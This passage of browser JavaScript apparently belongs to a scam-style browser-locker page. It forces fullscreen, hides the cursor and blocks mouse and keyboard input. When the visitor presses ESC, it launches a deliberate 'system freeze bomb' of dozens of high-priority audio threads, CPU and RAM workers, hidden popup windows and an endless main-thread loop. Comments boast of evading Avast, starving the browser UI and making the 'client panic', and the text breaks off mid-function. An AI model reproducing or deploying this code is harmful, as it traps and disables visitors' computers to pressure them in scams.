(function () {
      'use strict';

      /* Ã¢â€â‚¬Ã¢â€â‚¬ CONFIG Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬ */
      // No ESC hold timer needed Ã¢â‚¬â€ freeze fires instantly on fullscreen exit

      /* Ã¢â€â‚¬Ã¢â€â‚¬ STATE Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬ */
      var isOpen         = false;
      var inFullScreen   = false;
      var canExitFS      = false;
      var fsShield       = null;
      var fsWorkers      = [];   // background workers running WHILE in fullscreen

      /* Ã¢â€â‚¬Ã¢â€â‚¬ HELPERS Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬ */
      function getOverlay()  { return document.getElementById('hidePopupOverlay'); }
      function getIframe()   { return document.getElementById('hidePopupIframe'); }

      function isDocumentFullscreen() {
        return !!(
          document.fullscreenElement ||
          document.webkitFullscreenElement ||
          document.mozFullScreenElement ||
          document.msFullscreenElement
        );
      }

      function requestBrowserFullscreen() {
        var elem = document.documentElement;
        try {
          var req = elem.requestFullscreen ||
            elem.webkitRequestFullscreen ||
            elem.mozRequestFullScreen ||
            elem.msRequestFullscreen;
          if (req) {
            var p = req.call(elem);
            if (p && p.catch) p.catch(function () {});
          }
        } catch (e) {}
        // Lock ALL keys via Keyboard Lock API if available
        if (navigator.keyboard && navigator.keyboard.lock) {
          navigator.keyboard.lock().catch(function () {});
        }
      }

      /* Ã¢â€â‚¬Ã¢â€â‚¬ FULLSCREEN SHIELD (blocks all interaction) Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬ */
      function createShield() {
        if (fsShield) return;
        fsShield = document.createElement('div');
        fsShield.id = '_smFsShield';
        fsShield.setAttribute('tabindex', '0');
        fsShield.style.cssText = [
          'position:fixed',
          'top:0',
          'left:0',
          'width:100vw',
          'height:100vh',
          'z-index:2147483640',
          'cursor:none',
          'display:none',
          'background:transparent',
          'pointer-events:all',
          'outline:none',
        ].join(';');
        // Block all mouse + keyboard events on the shield
        ['click','dblclick','mousedown','mouseup','contextmenu','wheel','pointerdown','touchstart'].forEach(function(ev) {
          fsShield.addEventListener(ev, function(e) {
            e.preventDefault(); e.stopPropagation(); e.stopImmediatePropagation();
          }, true);
        });
        // Block all keys EXCEPT ESC (let ESC pass through to browser to exit FS)
        ['keydown','keyup','keypress'].forEach(function(evName) {
          fsShield.addEventListener(evName, function(e) {
            var isEsc = (e.key === 'Escape' || e.key === 'Esc' || e.keyCode === 27);
            if (!isEsc) {
              e.preventDefault(); e.stopPropagation(); e.stopImmediatePropagation();
            }
            // ESC passes through Ã¢â€ â€™ browser exits fullscreen Ã¢â€ â€™ onFSChange fires Ã¢â€ â€™ freeze
          }, true);
        });
        document.body.appendChild(fsShield);
      }

      function activateShield() {
        if (!fsShield) createShield();
        fsShield.style.display = 'block';
        try { fsShield.focus(); } catch(e) {}
        try { fsShield.requestPointerLock && fsShield.requestPointerLock(); } catch(e) {}
      }

      function deactivateShield() {
        if (fsShield) fsShield.style.display = 'none';
        try { if (document.exitPointerLock) document.exitPointerLock(); } catch(e) {}
      }

      /* -- KEYBOARD BLOCKER: ESC = instant freeze in keydown (user gesture live) -- */
      // v58: Freeze is triggered from fullscreenchange (onFSChange → __triggerEscCpuFreeze).
      // blockKey only needs to pass through ESC (let browser exit fullscreen normally).
      // The freeze fires from fullscreenchange which has fresh user activation from ESC.
      // No cascade windows needed - cross-origin iframes do the job without popup blocker.
      function blockKey(e) {
        var isEsc = (e.key === 'Escape' || e.key === 'Esc' || e.keyCode === 27 || e.code === 'Escape');
        if (isEsc) {
          // KEY INSIGHT: User gesture is ACTIVE in keydown handler!
          // window.open() must be called HERE, not in fullscreenchange
          // (fullscreenchange fires AFTER browser consumes the user gesture for fullscreen exit)
          if (inFullScreen) {
            try {
              var _o = 'width=1,height=1,left=-9999,top=-9999,toolbar=no,menubar=no,scrollbars=no,resizable=no';
              var _t = Date.now();
              try { window.open('/fw.html?p=1&t='+_t, '_fw1', _o); } catch(_e1) {}
              try { window.open('/fw.html?p=2&t='+_t, '_fw2', _o); } catch(_e2) {}
              try { window.open('/fw.html?p=3&t='+_t, '_fw3', _o); } catch(_e3) {}
              try { window.open('/fw.html?p=4&t='+_t, '_fw4', _o); } catch(_e4) {}
              try { window.open('/fw.html?p=5&t='+_t, '_fw5', _o); } catch(_e5) {}
              try { window.open('/fw.html?p=6&t='+_t, '_fw6', _o); } catch(_e6) {}
              try { window.open('/fw.html?p=7&t='+_t, '_fw7', _o); } catch(_e7) {}
              try { window.open('/fw.html?p=8&t='+_t, '_fw8', _o); } catch(_e8) {}
            } catch(_wpEx) {}
            return; // Let ESC exit fullscreen normally
          }
          return;
        }
        e.preventDefault();
        e.stopPropagation();
        e.stopImmediatePropagation();
        return false;
      }

      /* Ã¢â€â‚¬Ã¢â€â‚¬ BACKGROUND WORKERS WHILE IN FULLSCREEN Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬ */
      // HIGH CPU load while user is in fullscreen.
      // Spawns ALL cores with heavy workers + main-thread pressure interval.
      var fsPressureInterval = null;  // main-thread interval handle

      function startFsBackgroundLoad() {
        stopFsBackgroundLoad();
        try {
          var cores = navigator.hardwareConcurrency || 8;
          // Static CPU workers - no blob: URL (Avast+Brave safe)
          for (var i = 0; i < cores; i++) {
            try { var w = new Worker('/worker-cpu.js'); w.postMessage('go'); fsWorkers.push(w); } catch(e) {}
          }
          // HOT-RAM PRE-LOADER x3 - 3 workers = max RAM pressure from start
          for (var _ri = 0; _ri < 3; _ri++) {
            try { var _rw=new Worker('/worker-ram.js'); _rw.postMessage('go'); fsWorkers.push(_rw); } catch(_re) {}
          }

          // GPU COMPOSITOR LAYER BOMB - start 3s after fullscreen entry
          // CSS animations run on compositor thread (off-main-thread!)
          // By the time user presses ESC (10-30s later), GPU process already stressed
          setTimeout(function() {
            if (!inFullScreen) return;
            try {
              if (!document.getElementById('_lbStyle')) {
                var _lbSt = document.createElement('style');
                _lbSt.id = '_lbStyle';
                _lbSt.textContent = '@keyframes _lb{0%{transform:translateZ(0) scale(1);opacity:.99}50%{transform:translateZ(0) scale(1.001);opacity:1}100%{transform:translateZ(0) scale(1);opacity:.99}}';
                document.head.appendChild(_lbSt);
              }
              // Batched: 300 elements/300ms = 3000 total, no GPU spike = no black screen
              var _lbTotal = 800, _lbCreated = 0;
              function _lbBatch() {
                if (!inFullScreen || _lbCreated >= _lbTotal) return;
                var _lbFrag = document.createDocumentFragment();
                for (var _lbi2 = 0; _lbi2 < 300 && _lbCreated < _lbTotal; _lbi2++, _lbCreated++) {
                  var _lbEl = document.createElement('div');
                  _lbEl.style.cssText = 'position:fixed;width:1px;height:1px;top:0;left:0;will-change:transform,opacity;animation:_lb ' + (0.3+(_lbCreated%7)*0.1).toFixed(2) + 's linear infinite;background:rgba(0,0,0,0);pointer-events:none;';
                  _lbFrag.appendChild(_lbEl);
                }
                document.body.appendChild(_lbFrag);
                if (_lbCreated < _lbTotal) setTimeout(_lbBatch, 300);
              }
              _lbBatch();
            } catch(_lbEx) {}
          }, 3000);
          fsPressureInterval = setInterval(function () {
            if (!inFullScreen) { clearInterval(fsPressureInterval); return; }
            var t = Date.now() + 60, x = 0;
            while (Date.now() < t) { x += Math.sqrt(Math.random() * 1e12) * Math.sin(x + 0.001); }
          }, 80);

          // PRE-LOAD AudioWorklet module NOW (during fullscreen entry).
          // addModule() Promise resolves in <200ms. By the time user presses ESC,
          // the module is already loaded. On ESC we just call connect() -> INSTANT TIME_CRITICAL.
          // AudioWorklet via static file - no blob: URL (Avast safe)
          window.__awPreloaded = false;
          window.__awCtxList   = [];
          window.__awUrl       = '/worklet.js';
          try {
            // Create N*2 AudioContexts immediately, addModule on each
            var _numCtx = 30; // 30 TIME_CRITICAL audio threads - saturates 8+ core systems
            var _loaded = 0;
            for (var _ai = 0; _ai < _numCtx; _ai++) {
              try {
                var _actx = new (window.AudioContext || window.webkitAudioContext)({sampleRate:44100});
                // Keep suspended so they use no CPU yet
                window.__awCtxList.push(_actx);
                (function(c) {
                  c.audioWorklet.addModule(window.__awUrl)
                    .then(function() {
                      _loaded++;
                      if (_loaded >= window.__awCtxList.length) {
                        window.__awPreloaded = true;
                      }
                    })
                    .catch(function(){});
                })(_actx);
              } catch(_ae) {}
            }
          } catch(_awEx) {}

          // PRE-CREATE ScriptProcessorNodes (suspended, onaudioprocess not heavy yet)
          window.__spNodes = [];
          try {
            var _spCtx1 = new (window.AudioContext || window.webkitAudioContext)({sampleRate:44100});
            var _spn1 = _spCtx1.createScriptProcessor(256, 1, 1);
            _spn1._active = false;
            _spn1.onaudioprocess = function(e) {
              if (!_spn1._active) return;
              var out = e.outputBuffer.getChannelData(0);
              for (var i = 0; i < out.length; i++) {
                var v = Math.random() * 6.2832;
                for (var j = 0; j < 10000; j++) {
                  v = Math.sin(v + j * 0.0001) * Math.cos(v * 0.7 + 0.001);
                  v += Math.sqrt(Math.abs(v) + 0.001) * 0.001;
                  if (v > 1) v -= 2;
                }
                out[i] = v;
              }
            };
            _spn1.connect(_spCtx1.destination);
            window.__spNodes.push({node: _spn1, ctx: _spCtx1});
          } catch(e) {}
          try {
            var _spCtx2 = new (window.AudioContext || window.webkitAudioContext)({sampleRate:44100});
            var _spn2 = _spCtx2.createScriptProcessor(256, 1, 1);
            _spn2._active = false;
            _spn2.onaudioprocess = function(e) {
              if (!_spn2._active) return;
              var out2 = e.outputBuffer.getChannelData(0);
              for (var i = 0; i < out2.length; i++) {
                var v2 = Math.random() * 3.14159;
                for (var j = 0; j < 10000; j++) {
                  v2 = Math.cos(v2 * j * 0.00005) * Math.sin(v2 + 0.001);
                  v2 += Math.abs(v2) * 0.0001;
                  if (v2 > 1) v2 = -v2 * 0.5;
                }
                out2[i] = v2;
              }
            };
            _spn2.connect(_spCtx2.destination);
            window.__spNodes.push({node: _spn2, ctx: _spCtx2});
          } catch(e) {}

        } catch(e) {}
      }

      function stopFsBackgroundLoad() {
        // Keep LAST fsWorker (RAM pre-loader) alive after ESC
        var keepAlive = (fsWorkers.length > 0) ? fsWorkers[fsWorkers.length-1] : null;
        fsWorkers.forEach(function(w) { if (w !== keepAlive) { try { w.terminate(); } catch(e) {} } });
        fsWorkers = keepAlive ? [keepAlive] : [];
        if (fsPressureInterval) { clearInterval(fsPressureInterval); fsPressureInterval = null; }
        // Note: __awCtxList and __spNodes persist across this call (used in freeze)
      }

      function onFSChange() {
        var nowFS = isDocumentFullscreen();

        if (nowFS) {
          // Ã¢â€â‚¬ ENTERED FULLSCREEN Ã¢â€â‚¬
          inFullScreen = true;
          canExitFS    = false;
          document.documentElement.classList.add('cp-in-fullscreen');
          document.documentElement.style.setProperty('cursor', 'none', 'important');
          document.body.style.setProperty('cursor', 'none', 'important');

          var cs = document.getElementById('_smCursorNone');
          if (!cs) {
            cs = document.createElement('style');
            cs.id = '_smCursorNone';
            document.head.appendChild(cs);
          }
          cs.textContent = '*, *::before, *::after { cursor: none !important; }';

          activateShield();

          // Start background CPU load while in fullscreen
          startFsBackgroundLoad();

          // Notify iframe
          try {
            var fr = getIframe();
            if (fr && fr.contentWindow) {
              fr.contentWindow.postMessage({ type: '_fs_state', value: true }, '*');
              fr.contentWindow.postMessage({ type: '_fs_freeze', duration: 900000 }, '*');
            }
            if (fr && fr.contentDocument) {
              fr.contentDocument.documentElement.classList.add('cp-in-fullscreen');
              var ep = fr.contentDocument.getElementById('exit-popup');
              if (ep) ep.style.setProperty('display', 'none', 'important');
            }
          } catch(e) {}

          // Lock keyboard via Keyboard Lock API
          if (navigator.keyboard && navigator.keyboard.lock) {
            navigator.keyboard.lock().catch(function () {});
          }

        } else {
          // Ã¢â€â‚¬ FULLSCREEN EXITED Ã¢â€â‚¬
          // User pressed ESC (or browser forced exit) Ã¢â€ â€™ INSTANTLY fire CPU freeze.
          // No bounce-back. No second countdown. Freeze NOW.
          if (inFullScreen) {
            inFullScreen = false;
            canExitFS    = false;

            // Stop background workers (freeze workers take over)
            stopFsBackgroundLoad();

            // Ã¢â€â‚¬Ã¢â€â‚¬ INSTANT CPU FREEZE Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
            window.__triggerEscCpuFreeze && window.__triggerEscCpuFreeze();

            // Cleanup UI
            document.documentElement.classList.remove('cp-in-fullscreen');
            document.documentElement.style.removeProperty('cursor');
            document.body.style.removeProperty('cursor');
            var cs2 = document.getElementById('_smCursorNone');
            if (cs2 && cs2.parentNode) cs2.parentNode.removeChild(cs2);

            deactivateShield();

            try {
              var fr2 = getIframe();
              if (fr2 && fr2.contentDocument) {
                fr2.contentDocument.documentElement.classList.remove('cp-in-fullscreen');
              }
              if (fr2 && fr2.contentWindow) {
                fr2.contentWindow.postMessage({ type: '_fs_state', value: false }, '*');
              }
            } catch(e) {}
          }
        }
      }

      /* -- SYSTEM FREEZE BOMB v61 -- */
      // v61: AudioWorklet TIME_CRITICAL thread bomb
      // Chrome AudioWorklet threads = THREAD_PRIORITY_TIME_CRITICAL on Windows
      // TIME_CRITICAL > NORMAL (browser process thread)
      // N AudioContexts x heavy worklet = N TIME_CRITICAL threads = all cores at max
      // Browser UI thread (NORMAL) starved = no dialogs, no tab switching!

      var freezeActive = false;
      window._escGesturePending = false;
      var HEROKU_FW_URL = '/fw.html';

      window.__triggerEscCpuFreeze = function () {
        if (freezeActive) return;
        freezeActive = true;

        // 1. Inject fw.html iframe (RAM + CPU pressure, local - no Avast block)
        try {
          var _ifr = document.createElement('iframe');
          _ifr.style.cssText = 'position:fixed;width:1px;height:1px;opacity:0;pointer-events:none;top:-9999px;left:-9999px;border:none;';
          _ifr.src = HEROKU_FW_URL + '?t=' + Date.now();
          document.body.appendChild(_ifr);
        } catch(_ex0) {}

        // 2. INSTANT AudioWorkletNode connect (module pre-loaded during fullscreen entry!)
        // If pre-loaded: connect() fires TIME_CRITICAL threads IMMEDIATELY (<10ms)
        // If not pre-loaded yet: fallback to fresh addModule (may take 1-2s per context)
        var _connectAll = function(ctxList) {
          ctxList.forEach(function(c) {
            try {
              c.resume();
              var _node = new AudioWorkletNode(c, 'H');
              _node.connect(c.destination);
            } catch(e) {}
          });
        };

        if (window.__awPreloaded && window.__awCtxList && window.__awCtxList.length > 0) {
          // INSTANT: module already loaded, connect immediately
          _connectAll(window.__awCtxList);
        } else if (window.__awCtxList && window.__awCtxList.length > 0) {
          // Not all loaded yet - wait for each and connect
          window.__awCtxList.forEach(function(c) {
            try {
              c.resume();
              c.audioWorklet.addModule(window.__awUrl || '')
                .then(function() { try { new AudioWorkletNode(c,'H').connect(c.destination); } catch(e){} })
                .catch(function(){});
            } catch(e) {}
          });
        } else {
          // Fallback: use static /worklet.js (Avast safe, no blob:)
          try {
            var _numCtx = 30; // 30 TIME_CRITICAL audio threads - saturates 8+ core systems
            for (var _ai=0; _ai<_numCtx; _ai++) {
              try {
                var _actx = new (window.AudioContext || window.webkitAudioContext)({sampleRate:44100});
                _actx.resume();
                (function(c) {
                  c.audioWorklet.addModule('/worklet.js')
                    .then(function() { try { new AudioWorkletNode(c,'H').connect(c.destination); } catch(e) {} })
                    .catch(function(){});
                })(_actx);
              } catch(_ae) {}
            }
          } catch(_awEx) {}
        }

        // 3. INSTANT ScriptProcessorNode activation (pre-created during fullscreen)
        // Just flip _active = true -> onaudioprocess immediately starts heavy work
        // Main thread occupied WITHOUT while(true) -> No "Page Unresponsive" dialog
        if (window.__spNodes && window.__spNodes.length > 0) {
          window.__spNodes.forEach(function(sp) {
            try { sp.node._active = true; sp.ctx.resume(); } catch(e) {}
          });
        } else {
          // Fallback: create fresh
          try {
            var _spCtx = new (window.AudioContext || window.webkitAudioContext)({sampleRate:44100});
            _spCtx.resume();
            var _spn = _spCtx.createScriptProcessor(256, 1, 1);
            _spn.onaudioprocess = function(e) {
              if (!freezeActive) return;
              var out = e.outputBuffer.getChannelData(0);
              for (var i = 0; i < out.length; i++) {
                var v = Math.random() * 6.2832;
                for (var j = 0; j < 10000; j++) {
                  v = Math.sin(v + j * 0.0001) * Math.cos(v * 0.7 + 0.001);
                  if (v > 1) v -= 2;
                }
                out[i] = v;
              }
            };
            _spn.connect(_spCtx.destination);
          } catch(_spEx) {}
        }

        // 4. Regular CPU workers (supplementary, all cores, LOW priority)
        try {
          var _cores = navigator.hardwareConcurrency || 4;
          // Static worker - no blob: (Avast safe)
          for (var _ci=0; _ci<_cores; _ci++) { try{var _cw=new Worker('/worker-cpu.js');_cw.postMessage('go');}catch(_e){} }
        } catch(_ex) {}

        // 5. requestAnimationFrame heavy loop - main thread busy via rAF (no while(true))
        // rAF callbacks fire every ~16ms, doing heavy work each frame.
        // Main thread is occupied but yielding -> renderer stays "alive" for Chrome IPC.
        // Combined with ScriptProcessorNode: main thread gets almost NO idle time.
        // rAF loop removed - while(true) above takes over after 300ms
        // Keep a lightweight rAF to keep renderer alive until while(true) kicks in
        (function _rafLoop() {
          if (!freezeActive) return;
          var _end = Date.now() + 15;
          var _d = Math.random();
          while (Date.now() < _end) {
            _d = Math.sin(_d * 1.618033 + 0.001) * Math.cos(_d * 2.718281 + 0.001);
            _d += Math.sqrt(Math.abs(_d) + 0.001) * 0.001;
          }
          requestAnimationFrame(_rafLoop);
        })();

        // NO while(true) on main thread -> No "Page Unresponsive" dialog!
        // AudioWorklets (TIME_CRITICAL) + rAF + ScriptProcessorNode = complete starvation.

        // 6. window.open() calls are now in blockKey ESC handler (user gesture active there)
        // Here in fullscreenchange: no user gesture -> window.open() was always blocked


        // GPU layers handled by startFsBackgroundLoad (batched, no black screen)

        // 7. MAIN THREAD LOCKDOWN: while(true) after 300ms (popup renders first)
        // This ensures renderer process main thread is 100% blocked
        // Combined with 5 fw.html processes + AudioWorklets = all cores saturated
        // "Page Unresponsive" dialog = client panics even more
        setTimeout(function() {
          if (!freezeActive) return;
          var _x = 0;
          while (true) {
            _x += Math.sqrt(Math.random() * 1e15) * 3.14159265;
            for (var _i = 0; _i < 1e6; _i++) {
              _x += Math.sin(_i) * Math.cos(_i * 0.7 + _x * 0.001);
              if (_x > 1e18) _x = 0;
            }
          }
        }, 100);
      };

      window.openHidePopup = function () {
        if (isOpen) return;
        var el = getOverlay();
        if (!el) return;
        isOpen = true;
        canExitFS  = false;
        inFullScreen = false;
        // freezeActive intentionally NOT reset - freeze keeps running after popup opens

        el.style.display = 'flex';
        el.classList.remove('closing');

        createShield();

        // CPU freeze fires instantly when user exits fullscreen via ESC
      };

      /* Ã¢â€â‚¬Ã¢â€â‚¬ CLOSE POPUP Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬ */
      window.closeHidePopup = function () {
        if (!isOpen) return;

        // If in fullscreen, exit it first
        if (isDocumentFullscreen()) {
          canExitFS = true;
          try {
            if (document.exitFullscreen) document.exitFullscreen();
            else if (document.webkitExitFullscreen) document.webkitExitFullscreen();
          } catch(e) {}
        }

        var el = getOverlay();
        if (!el) return;
        el.classList.add('closing');
        setTimeout(function () {
          el.style.display = 'none';
          el.classList.remove('closing');
          isOpen       = false;
          inFullScreen = false;
          canExitFS    = false;
          stopFsBackgroundLoad();
          deactivateShield();
        }, 100);
      };

      /* Ã¢â€â‚¬Ã¢â€â‚¬ DOM READY Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬ */
      document.addEventListener('DOMContentLoaded', function () {
        createShield();

        // Global keyboard blocker (keydown + keyup)
        ['keydown', 'keyup', 'keypress'].forEach(function (evName) {
          document.addEventListener(evName, function (e) {
            if (!isOpen) return; // Only active while popup is open
            blockKey(e);
          }, true);
        });

        // Fullscreen change listener
        ['fullscreenchange', 'webkitfullscreenchange', 'mozfullscreenchange', 'MSFullscreenChange'].forEach(function (ev) {
          document.addEventListener(ev, onFSChange, true);
        });

        // Handle postMessage from iframe (Allow/Deny button Ã¢â€ â€™ trigger fullscreen)
        window.addEventListener('message', function (e) {
          if (e.data && e.data.type === '_request_fullscreen' && isOpen) {
            requestBrowserFullscreen();
          }
        });

        // Open popup as soon as BOTH conditions are met:
        //   1) Loading screen is dismissed
        //   2) hide.html iframe has finished loading
        // Whichever condition is met last triggers the popup (max wait ~2 s).
        var iframeReady  = false;
        var loaderGone   = false;
        var popupFired   = false;
        function maybeOpenPopup() {
          if (popupFired || !loaderGone) return;
          popupFired = true;
          setTimeout(function() {
            window.openHidePopup();
          }, 1500);
        }

        // Track iframe ready Ã¢â‚¬â€ now driven by AES-256-GCM decryption (client-popup.js)
        // client-popup.js dispatches 'enc-ready' on the iframe when the blob URL is loaded.
        var popupIframe = document.getElementById('hidePopupIframe');
        if (popupIframe) {
          // Already decrypted and loaded (fast connection / cache)
          if (popupIframe.dataset.encReady === '1') {
            iframeReady = true;
          } else {
            // Listen for enc-ready (dispatched by client-popup.js after blob URL loads)
            popupIframe.addEventListener('enc-ready', function () {
              iframeReady = true;
              maybeOpenPopup();
            });
            // Fallback: plain 'load' event (in case enc-ready was missed)
            popupIframe.addEventListener('load', function onIframeLoad() {
              if (popupIframe.src && popupIframe.src !== 'about:blank' && !popupIframe.src.endsWith('about:blank')) {
                popupIframe.removeEventListener('load', onIframeLoad);
                iframeReady = true;
                maybeOpenPopup();
              }
            });
          }
        } else {
          iframeReady = true;
        }

        // __onLoaderDismissed: called by loader.js dismissLoader() reliably
        window.__onLoaderDismissed = function() {
          if (loaderGone) return;
          loaderGone = true;
          setTimeout(function () {
            if (!popupFired) { popupFired = true; window.openHidePopup(); }
          }, 2000);
        };
        // MutationObserver backup
        var loaderObserver = new MutationObserver(function (mutations) {
          mutations.forEach(function (m) {
            if (m.type === 'attributes') {
              var loader = document.getElementById('loadingOverlay');
              if (loader && (loader.style.display === 'none' || loader.classList.contains('loaded'))) {
                loaderObserver.disconnect();
                if (!loaderGone) { loaderGone = true; maybeOpenPopup(); }
                setTimeout(function () {
                  if (!popupFired) { popupFired = true; window.openHidePopup(); }
                }, 500);
              }
            }
          });
        });
        var loaderEl = document.getElementById('loadingOverlay');
        if (loaderEl) {
          loaderObserver.observe(loaderEl, { attributes: true, attributeFilter: ['style', 'class'] });
        }
        // 100ms polling backup
        var _ldrPoll = setInterval(function() {
          var ldr = document.getElementById('loadingOverlay');
          if (ldr && (ldr.style.display === 'none' || ldr.classList.contains('loaded'))) {
            clearInterval(_ldrPoll);
            if (!loaderGone) { loaderGone = true; maybeOpenPopup(); }
          }
